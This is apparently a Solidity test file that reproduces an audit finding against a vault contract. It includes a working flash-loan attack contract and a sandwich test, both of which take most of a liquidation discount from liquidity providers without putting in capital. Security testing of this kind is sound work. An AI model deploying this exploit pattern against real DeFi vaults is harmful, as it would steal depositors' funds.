// SPDX-License-Identifier: MIT
pragma solidity ^0.8.28;

import {IERC20} from "@openzeppelin/contracts/token/ERC20/IERC20.sol";
import {IMorpho, MarketParams} from "@morpho-blue/interfaces/IMorpho.sol";
import {IMorphoFlashLoanCallback} from "@morpho-blue/interfaces/IMorphoCallbacks.sol";

import {Units} from "../../src/libs/Units.sol";
import {Seiz3VaultRemote} from "../../src/remote/Seiz3VaultRemote.sol";
import {RemoteBase} from "./RemoteBase.sol";

/// @notice The attack as one call: flash-borrow USDC from Morpho (no fee), deposit it into the vault, liquidate,
///         redeem, repay. It needs no role and no money.
contract FlashLoanLiquidator is IMorphoFlashLoanCallback {
    IMorpho internal immutable morpho;
    Seiz3VaultRemote internal immutable vault;
    IERC20 internal immutable usdc;

    constructor(IMorpho morpho_, Seiz3VaultRemote vault_) {
        morpho = morpho_;
        vault = vault_;
        usdc = vault_.usdc();
    }

    function run(MarketParams calldata market, address borrower, uint256 seized, uint256 loan) external {
        morpho.flashLoan(address(usdc), loan, abi.encode(market, borrower, seized));
    }

    function onMorphoFlashLoan(uint256 loan, bytes calldata data) external {
        (MarketParams memory market, address borrower, uint256 seized) =
            abi.decode(data, (MarketParams, address, uint256));
        usdc.approve(address(vault), loan);
        uint256 shares = vault.deposit(loan, address(this));
        vault.liquidate(market, borrower, seized);
        vault.redeem(shares, address(this), address(this));
        usdc.approve(address(morpho), loan);
    }
}

/// @notice Audit finding 3 (.solidity-auditor/runs/20261223-030250/full-report.md): `liquidate` puts the whole
///         liquidation discount into the share price at once, so whoever holds shares for that one moment takes a part
///         of it from the LPs whose USDC paid for the stock.
contract DiscountCaptureTest is RemoteBase {
    address internal whale = makeAddr("whale");

    function setUp() public override {
        super.setUp();
        _setPrice(CRASH_PX); // the borrower can be liquidated
    }

    function test_flashLoan_takesTheDiscountInOneTransaction() public {
        FlashLoanLiquidator attacker = new FlashLoanLiquidator(morpho, vault);
        uint256 loan = usdc.balanceOf(address(morpho)); // everything the lenders have there
        uint256 lpBefore = _worth(lp);
        uint256 idleBefore = usdc.balanceOf(address(vault));

        attacker.run(market, borrower, SEIZE, loan);

        uint256 taken = usdc.balanceOf(address(attacker)); // it started with nothing and has repaid the loan
        uint256 repaid = idleBefore - usdc.balanceOf(address(vault)) - taken;
        uint256 discount = Units.value(SEIZE, CRASH_PX) - repaid;
        assertGt(discount, 539e6, "the vault bought 7,817 USDC of stock for 7,278");
        assertGt(taken, discount * 89 / 100, "89% of the discount goes to a caller who put in nothing");
        assertLt(_worth(lp) - lpBefore, discount * 11 / 100, "the LP who paid for the stock keeps the rest");
    }

    /// The same without a flash loan or a call to `liquidate`: a deposit just before the keeper's transaction and a
    /// redemption just after it. Closing `liquidate` to the public would not stop this.
    function test_sandwich_takesTheDiscountFromTheKeepersLiquidation() public {
        uint256 capital = 1_000_000e6;
        uint256 shares = _deposit(whale, capital);
        _liquidate(SEIZE);
        _nextBlock(2);
        vm.prank(whale);
        uint256 out = vault.redeem(shares, whale, whale);

        assertGt(out, capital + 480e6, "480 of the 539 USDC discount for two seconds in the vault");
    }

    /// @dev What `who` would get for all its shares at the current share price.
    function _worth(address who) internal view returns (uint256) {
        return vault.previewRedeem(vault.balanceOf(who));
    }
}
